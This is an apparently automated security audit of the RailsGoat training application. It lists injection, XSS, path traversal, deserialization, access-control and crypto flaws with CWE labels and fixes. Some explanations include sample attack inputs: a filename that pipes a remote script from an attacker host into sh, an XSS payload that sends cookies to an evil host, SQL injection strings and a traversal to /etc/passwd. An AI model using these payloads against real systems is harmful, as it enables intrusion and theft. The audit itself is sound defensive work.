
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
ADD . /myapp
```
- **Explanation**: The image never declares a `USER`, so the application runs as root. If the Rails process is compromised (e.g., via RCE in a gem or app code), the attacker gains root inside the container, making container escape and tampering with the filesystem far easier. Add a non-root user and drop privileges.

## app/controllers/admin_controller.rb

### [HIGH] SQL Injection via column names in analytics
- **File**: `app/controllers/admin_controller.rb:13,17`
- **CWE**: CWE-89
- **Evidence**:
```
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns attacker-controlled `params[:field]` hash keys, which are joined and interpolated into the SQL SELECT field list inside `Analytics.hits_by_ip`. An attacker (or a lower-privileged admin) can submit a field key such as `* from users;--` to inject arbitrary SQL, exfiltrate or modify data.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
...
user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed to `update` without strong parameters (`permit`). Any authenticated user who can reach this action can submit `user[admin]=true` (or change `email`, `password`, etc.) of any user, escalating privileges to administrator.

### [HIGH] Broken authorization check bypassed for admin_id "1"
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization callback is skipped entirely whenever `params[:admin_id] == "1"`. Any unauthenticated/low-privileged user can invoke admin actions (e.g. `update_user`, `delete_user`, `dashboard`) by setting `admin_id=1` in the request, bypassing the access control. Additionally, `get_user` is exempted from authorization for all IDs, leaking arbitrary user data to non-admins.

### [MEDIUM] Unauthorized access to arbitrary user data via get_user
- **File**: `app/controllers/admin_controller.rb:27-28`
- **CWE**: CWE-200
- **Evidence**:
```
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `get_user` is excluded from the `administrative` before_action, so any user can enumerate `admin_id` values and retrieve other users' profile data (rendered with admin toggle state), an information disclosure.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass on all mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` check, so every action in this API controller is accessible to unauthenticated users. Additionally, the `mobile_request?` before_action is only a predicate — its return value does not halt the request chain (no `halt`/`head` on failure), so even the weak user-agent check (`request.user_agent =~ /ios|android/i`, trivially spoofed) never blocks anyone. Any anonymous attacker can invoke `show`/`index` and read application data.

### [CRITICAL] Unsafe constantization of user-controlled parameter (arbitrary class instantiation / mass data exposure)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is fully attacker-controlled and passed to `constantize` with no allowlist. An attacker can instantiate any class in the application (e.g. `User`, or dangerous classes whose constructors/`find`/`all` have side effects), and dump arbitrary database tables via `model.all.to_json` / `model.find(...)` — including `User` records with password hashes, tokens, and other sensitive columns, since `to_json` serializes all attributes without authorization scoping. Combined with the missing authentication above, this is a full unauthenticated data-disclosure primitive.

### [HIGH] Unauthenticated mass data dump of arbitrary models
- **File**: `app/controllers/api/v1/mobile_controller.rb:18`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-862 (Missing Authorization)
- **Evidence**:
```
respond_with model.all.to_json
```
- **Explanation**: `index` serializes every record of the attacker-chosen model with no pagination, scoping, or attribute filtering. Even for legitimate mobile clients, this exposes all columns of all rows (e.g. `users` table including `password_digest`, API keys), enabling large-scale data exfiltration.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs on any state-changing request. An attacker can craft a malicious page that submits forged POST/PUT/DELETE requests (e.g., fund transfers, admin actions) on behalf of an authenticated user whose session cookie is sent automatically.

### [HIGH] Session fixation / weak authentication token handling
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-384
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: Authentication relies on a static `auth_token` cookie with no rotation on login/logout and no `reset_session` on successful authentication. If an attacker obtains or fixes the token (e.g., via XSS or a subdomain cookie injection), they get persistent session hijacking. Additionally, `authenticated` calls `reset_session` only when unauthenticated, never regenerating the session on login, enabling session fixation.

### [MEDIUM] Open redirect via unvalidated redirect path
- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: `request.fullpath` is attacker-controlled and embedded into the redirect URL without validation. A crafted request path (e.g., `//evil.com/...` or containing a `url` parameter consumed by downstream login logic) can redirect users to an attacker-controlled site after login, enabling phishing.

### [MEDIUM] Reflected user input stored without sanitization (XSS enabler)
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is a no-op passthrough exposed as a helper. Any CSS/HTML passed through it is rendered unescaped, allowing attackers to inject arbitrary CSS/HTML leading to stored or reflected XSS wherever this helper is used.

### [LOW] Host header injection into mailer URLs
- **File**: `app/controllers/application_controller.rb:15`
- **CWE**: CWE-644
- **Evidence**:
```
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The `Host` header is attacker-controlled and is persisted into global mailer URL options. Password-reset or notification emails could contain links pointing to an attacker's domain (host header poisoning / cache poisoning of email links).

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation via user-controlled `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is fully attacker-controlled, so any constant in the application can be instantiated with an attacker-chosen argument (e.g. `File`, `Net::FTP`, or gadget classes). This can be leveraged for object injection, SSRF via network classes, or reading arbitrary files by passing a class whose constructor opens a path, and the resulting object is passed to `send_file`.

### [CRITICAL] Path traversal — arbitrary file download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used directly as the file path with no sanitization or restriction to the upload directory. An attacker can request `?name=/etc/passwd&type=File` (or `../../config/database.yml`) to download any file readable by the application process, including source code, credentials, and database configuration.

### [MEDIUM] Uploaded files stored in web-accessible `public/` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
```
- **Explanation**: User-uploaded benefit documents (potentially sensitive PII) are stored under `public/`, so any unauthenticated user can fetch them directly by URL (e.g. `/data/<filename>`) without any access control, bypassing the application's authorization entirely.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data via Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The attacker fully controls `params[:user]`, which is Base64-decoded and passed to `Marshal.load`. Ruby's `Marshal.load` can instantiate arbitrary objects, enabling RCE via gadget chains (e.g., ERB/`Gem::StubSpecification` chains). An attacker submits a crafted Marshal payload to execute arbitrary code on the server. No authentication is required (`skip_before_action :authenticated`).

### [HIGH] Predictable password reset tokens (unsalted MD5 of email + user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-49`
- **CWE**: CWE-341
- **Evidence**:
```
hash = Digest::MD5.hexdigest(email)
"#{id}-#{hash}"
```
- **Explanation**: The reset token is just the user ID plus an unsalted MD5 of the (often publicly known) email address. Anyone who knows a victim's email can compute the token offline and hit `confirm_token` to reset the victim's password — full account takeover. Tokens are also non-expiring and reusable.

### [HIGH] Broken access control: password reset without token verification
- **File**: `app/controllers/password_resets_controller.rb:5-12`
- **CWE**: CWE-620
- **Evidence**:
```
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
  ...
  user.password = params[:password]
  user.save!
```
- **Explanation**: `reset_password` never validates the reset token; it deserializes the "user" directly from a request parameter. An attacker can supply a serialized `User` object (e.g., `Marshal.dump(User.find_by(email:...))` base64-encoded, or a crafted object with a chosen `id`) and set an arbitrary password for any account, bypassing the token flow entirely.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated and marked `html_safe`, bypassing Rails output escaping. A link like `/password_resets?email=<script>document.location='//evil/'+document.cookie</script>` executes attacker JavaScript in the victim's browser (session theft/defacement).

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) in `destroy` — any user can delete any pay record
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is fetched by ID with no scoping to `current_user` (e.g. `current_user.pay.find_by_id`). Any authenticated user can delete another user's direct-deposit record by supplying an arbitrary `id`, causing denial of service / tampering with other users' payroll data.

### [HIGH] Decryption oracle endpoint — decrypts arbitrary ciphertext for any caller
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any attacker-supplied value and returns the plaintext with no ownership check or rate limiting. An attacker who obtains encrypted bank account numbers (e.g. from `show`, logs, or DB access) can submit them here to recover plaintext bank account numbers. It also serves as a generic decryption oracle for the application's key.

### [MEDIUM] Sensitive bank data exposed unfiltered in `show`
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-359
- **Evidence**:
```ruby
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all model attributes with no allowlist. If the `Pay` model stores bank account/routing numbers (encrypted or plaintext), they are returned wholesale to the client, exposing full financial account details in API responses (and potentially logs/proxies).

### [LOW] Unhandled `save!` exception leaks 500 error details
- **File**: `app/controllers/pay_controller.rb:16`
- **CWE**: CWE-209
- **Evidence**:
```ruby
msg = true if pay.save!
```
- **Explanation**: `save!` raises on validation failure; depending on error handling configuration, the resulting 500 page/framework error may leak stack traces and validation internals to the attacker, and no input validation is performed on bank account/routing numbers before storage.

## app/controllers/sessions_controller.rb

### [HIGH] Open redirect via user-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to `redirect_to` after successful login. An attacker can craft a phishing link such as `https://app.example.com/login?url=https://evil.example.com` (or `//evil.example.com`); after the victim authenticates, they are redirected to the attacker-controlled site, enabling credential/ phishing campaigns that leverage trust in the legitimate domain. The value should be validated against a whitelist of local paths (e.g., only allow paths starting with `/` and not `//`).

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via user-controlled regex input with catastrophic backtracking
- **File**: `app/controllers/tutorials_controller.rb:18-45`
- **CWE**: CWE-1333 (also CWE-400)
- **Evidence**:
```ruby
def redos_email
  email = params[:email]
  email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
  is_valid = email =~ email_pattern
```
- **Explanation**: An attacker submits a crafted `email` parameter (e.g., long strings of `a.a.a.a...` without a terminating match) causing catastrophic backtracking. Even with Rails 8's 1-second `Regexp.timeout`, each request burns a full second of CPU; concurrent requests exhaust worker threads/CPUs, causing denial of service.

### [HIGH] ReDoS via nested quantifiers on user input
- **File**: `app/controllers/tutorials_controller.rb:52-61`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
username = params[:username]
username_pattern = /^(a+)+$/
is_valid = username =~ username_pattern
```
- **Explanation**: The canonical `(a+)+$` pattern exhibits exponential backtracking on input like `"a"*30 + "!"`. Each request consumes up to the 1s regex timeout of CPU; unauthenticated (line 4 skips `:authenticated`), so an attacker can trivially DoS the endpoint with parallel requests.

### [LOW] Unauthenticated tutorial endpoints exposing vulnerability details
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-693 / CWE-200
- **Evidence**:
```ruby
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All endpoints, including `supply_chain` and `check_dependencies`, are reachable without authentication and disclose internal security weaknesses (file paths, missing SRI, dependency state), aiding reconnaissance if deployed beyond a training environment.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: `params[:user][:id]` is interpolated directly into the SQL string. An attacker submits e.g. `id: "1' OR 1=1 --"` (or uses UNION/boolean payloads) to retrieve or update arbitrary users' records. Since the result feeds directly into `update`, an attacker can modify any account in the database, including admin accounts.

### [HIGH] Broken access control — any user can update any other user
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the targeted `user` belongs to `current_user`. An authenticated attacker submits a POST with `user[id]` set to another user's ID (e.g. an admin) and changes that victim's email, name, or password (lines 33-35), leading to full account takeover of arbitrary accounts.

### [HIGH] Mass assignment permitting `admin` attribute
- **File**: `app/controllers/users_controller.rb:50` (and `:55`)
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: `permit!` allows every parameter through, so during registration (`create`) an attacker can supply `user[admin]=true` (or any sensitive attribute such as password hashes/bypass fields) and self-escalate to admin. Even the "restricted" `user_params_without_password` explicitly whitelists `:admin`, letting any user grant themselves admin privileges via the update action.

### [LOW] Session fixation on signup
- **File**: `app/controllers/users_controller.rb:13`
- **CWE**: CWE-384
- **Evidence**:
```ruby
session[:user_id] = user.id
```
- **Explanation**: The session is not reset (`reset_session`) before logging the new user in, so a pre-authentication session identifier can be reused. If an attacker can fix a victim's session ID (e.g. via a link carrying the session cookie on a related subdomain), they inherit the victim's authenticated session.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) — missing authorization on user lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller fetches any user by an attacker-controlled `user_id` and only blocks non-existent users and admins. There is no check that the requested user matches the currently authenticated user (e.g., `current_user`). Any authenticated user can enumerate `user_id` values and view other users' work information, a classic broken access control / IDOR. Impact: unauthorized disclosure of other users' personal/employment data.

## app/models/benefits.rb

### [HIGH] Path traversal via unsanitized uploaded filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is client-controlled. An attacker can supply a filename like `../../config/initializers/evil.rb` (or `../../../../etc/cron.d/x`), causing the uploaded file to be written to arbitrary server-writable paths outside `public/data`, e.g. overwriting application code or startup scripts for remote code execution.

### [CRITICAL] OS command injection in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is interpolated directly into a shell command string. A filename such as `x; curl attacker.sh|sh; #` results in `cp ... x; curl ...` — arbitrary command execution on the server with the app's privileges. Even without the `;` trick, shell metacharacters in the filename alter command behavior. Use `system("cp", src, dst)` or `FileUtils.cp` instead.

### [MEDIUM] Uploaded files written to publicly served directory
- **File**: `app/models/benefits.rb:5-7`
- **CWE**: CWE-552
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
```
- **Explanation**: User-supplied files are stored under `public/`, which is served directly by the web server. Any uploaded content (including HTML/SVG containing scripts) is accessible to anyone at `/data/<filename>`, enabling stored XSS and unauthenticated access to uploaded data.

## app/models/user.rb

### [CRITICAL] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-328
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: MD5 is cryptographically broken and unsalted, enabling fast offline cracking/rainbow-table attacks if the password hash DB leaks. Use bcrypt/argon2 with per-user salts.

### [MEDIUM] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: Distinct errors for unknown email vs. wrong password let attackers enumerate valid account emails.

### [MEDIUM] Auth token derived deterministically from user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-340
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The auth token is a deterministic function of the sequential user ID rather than random entropy; if the encryption scheme/key is weak or known, tokens are predictable/guessable, allowing session hijacking. Use `SecureRandom` tokens.

## app/models/work_info.rb

### [HIGH] Hardcoded encryption key (hardcoded secret)
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-798
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key used to encrypt SSNs comes from a constant `KEY` (defined elsewhere in the codebase, typically a hardcoded literal). Anyone with source access (or a leaked repo) can decrypt every user's SSN. Keys must be loaded from a secret manager/environment, not source code.

### [HIGH] Plaintext SSN stored in database (encryption disabled)
- **File**: `app/models/work_info.rb:5,17-18`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
...
self.encrypted_ssn = aes.update(self.SSN) + aes.final
self.SSN = nil
```
- **Explanation**: The `before_save :encrypt_ssn` callback is commented out, so `SSN` is persisted in plaintext while the encryption code is dead. Any SQL injection, backup leak, or DB compromise exposes all users' SSNs. The comment "We should probably use this" confirms the intended control is not active.

### [MEDIUM] Unauthenticated CBC encryption (padding-oracle / tampering)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: AES-256-CBC is used without any MAC (no HMAC, no AES-GCM). Ciphertexts are malleable: an attacker with write access to `encrypted_ssn`/`iv` (e.g., via another injection flaw) can bit-flip ciphertext to alter decrypted SSN digits, and CBC decryption without authentication is susceptible to padding-oracle attacks if error/final failures are distinguishable. Use authenticated encryption (AES-GCM) or encrypt-then-MAC.

### [LOW] IV fetched per-user but key fixed; IV handling silently degrades
- **File**: `app/models/work_info.rb:16,25,34-37`
- **CWE**: CWE-329
- **Evidence**:
```
aes.iv = iv if iv != nil
...
raise "No IV for this User" unless self.key_management.try(:iv).present?
```
- **Explanation**: The IV is stored per-user in `key_management` while the key is global; if the association is missing, `iv` returns `nil` and the cipher silently runs with a nil/default IV (OpenSSL zero IV), producing deterministic, semantically weak encryption. IVs should be randomly generated per encryption and stored with the ciphertext.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Reflected/Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied data (set at signup or via account settings). Calling `html_safe` bypasses Rails' output escaping, so a first name such as `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in the header of every page the user visits. This is a stored XSS: an attacker registering an account with a malicious first name executes script in the context of any viewer of that header (e.g., admins reviewing the account), enabling session/cookie theft or actions on behalf of the victim. The comment at lines 41–46 confirms the developer intentionally disabled escaping. Fix: remove `.html_safe` and rely on default ERB escaping.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The fragment (`#`) portion of the URL is never sent to the server, so any server-side escaping is bypassed. An attacker crafts a link such as `https://site/sessions/new#lang=<img src=x onerror=alert(document.cookie)>`; the script decodes it and injects it into the DOM via `document.write`, executing arbitrary JavaScript in the victim's session context (cookie theft, credential harvesting on the login page, phishing).

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The token salt and encryption IV/key material are hardcoded in the repository. Anyone with access to the source (leaked repo, public repo, ex-employee, CI logs) can forge access tokens and decrypt/encrypt data protected by these values. Additionally, a static IV reused across encryptions weakens the encryption itself (CWE-329). These values should be moved to environment variables/secret management and rotated, and a random per-encryption IV should be used.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798
- **Evidence**:
```
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: A static secret key is hardcoded in the repository and used whenever the app runs outside production (development, test, staging-like environments). Anyone with access to the source code (public repo, leaked repo, dependency, CI logs) obtains the key, allowing them to forge signed/encrypted tokens, decrypt data, or bypass integrity checks in those environments. The key is also never rotated and is identical across all deployments using this code. The file itself acknowledges this is intentional for the RailsGoat training app, but as written it is still a hardcoded-secret weakness; secrets should come from ENV or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie exposed to JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, making it readable by client-side JavaScript. Any XSS vulnerability in the application (or an injected third-party script) allows an attacker to steal the session cookie with a simple `document.cookie` exfiltration and hijack the victim's authenticated session. The session store is a cookie store, so the cookie contains the session data itself, maximizing the impact of theft. The `HttpOnly` flag should be enabled (and `secure: true` in production) to mitigate this.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (and the Debian packages installed on top of it) reached end-of-life and is affected by numerous known CVEs in the Ruby interpreter and its bundled libraries (e.g., CVE-2021-41817 regex DoS, CVE-2022-28739 buffer over-read, multiple OpenSSL/libssl issues in the underlying Debian image). Any application built from this image inherits these vulnerabilities, and the image no longer receives security patches. Rebuild on a supported Ruby version (e.g., `ruby:3.2` or a maintained `ruby:2.7`-era slim image if pinned) and keep base images regularly updated.
